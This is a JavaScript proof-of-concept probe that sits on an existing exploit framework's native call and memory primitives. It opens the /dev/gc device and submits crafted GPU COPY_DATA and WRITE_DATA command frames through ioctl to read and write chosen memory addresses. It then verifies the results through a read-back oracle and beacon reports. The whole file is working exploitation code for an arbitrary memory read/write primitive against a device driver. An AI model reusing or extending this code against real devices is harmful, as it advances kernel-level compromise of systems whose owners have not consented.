// probe473 — corrected frame-format diagnostic (dst = 0x0100226e).
// F1 COPY_DATA at dw4 reads ring 0xf800044000 (expect 0xc0023f00): packet-at-dw4
//    + dst flag.
// F2 2-dword WRITE_DATA at dw4 writes 0x11223344 / 0x55667788 to 0xf800145000.
// F3/F4 COPY_DATA read the two dwords back. 4 frames.
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const HI = 0x000000f8;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let ctl = -1, w0 = -1, w1 = -1;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function ibtail(F) {
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
}
function copydw4(lo, hi) {
  zero(F); ibtail(F);
  write32(F + 0x00, 0xc0044000);
  write32(F + 0x04, 0x00100002);
  write32(F + 0x08, lo);
  write32(F + 0x0c, hi);
  write32(F + 0x10, 0x0100226e);
  write32(F + 0x14, 0);
}
function w2dw4(d0, d1, lo, hi) {
  zero(F); ibtail(F);
  write32(F + 0x00, 0xc0043700);
  write32(F + 0x04, 0x00000200);
  write32(F + 0x08, lo);
  write32(F + 0x0c, hi);
  write32(F + 0x10, d0);
  write32(F + 0x14, d1);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 9;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function oracle() { return Number((u64(ro) >> 8n) & 0xffffffffn); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, ER];
  if (R === 1) { copydw4(0x00044000, HI); return [FR('f1'), CL('c1'), ER]; }
  if (R === 2) return [RD('r1'), ER];
  if (R === 3) { w2dw4(0x11223344, 0x55667788, 0x00145000, HI); return [FR('f2'), CL('c2'), ER]; }
  if (R === 4) { copydw4(0x00145000, HI); return [FR('f3'), CL('c3'), ER]; }
  if (R === 5) return [RD('r2'), ER];
  if (R === 6) { copydw4(0x00145004, HI); return [FR('f4'), CL('c4'), ER]; }
  if (R === 7) return [RD('r3'), ER];
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); beacon('P473O', `fd=${fd}`); return false; }
  if (R === 2) { ctl = oracle(); beacon('P473A', `ring=0x${ctl.toString(16)}`); return false; }
  if (R === 5) { w0 = oracle(); beacon('P473B', `w0=0x${w0.toString(16)}`); return false; }
  if (R === 7) { w1 = oracle(); beacon('P473C', `w1=0x${w1.toString(16)}`); return false; }
  if (R === 8) {
    beacon('P473', `ring=0x${ctl.toString(16)}|w0=0x${w0.toString(16)}|w1=0x${w1.toString(16)}|copy=${ctl === 0xc0023f00 ? 1 : 0}|w2=${w0 === 0x11223344 && w1 === 0x55667788 ? 1 : 0}`);
    return false;
  }
  return false;
}
function poc_finish() {}
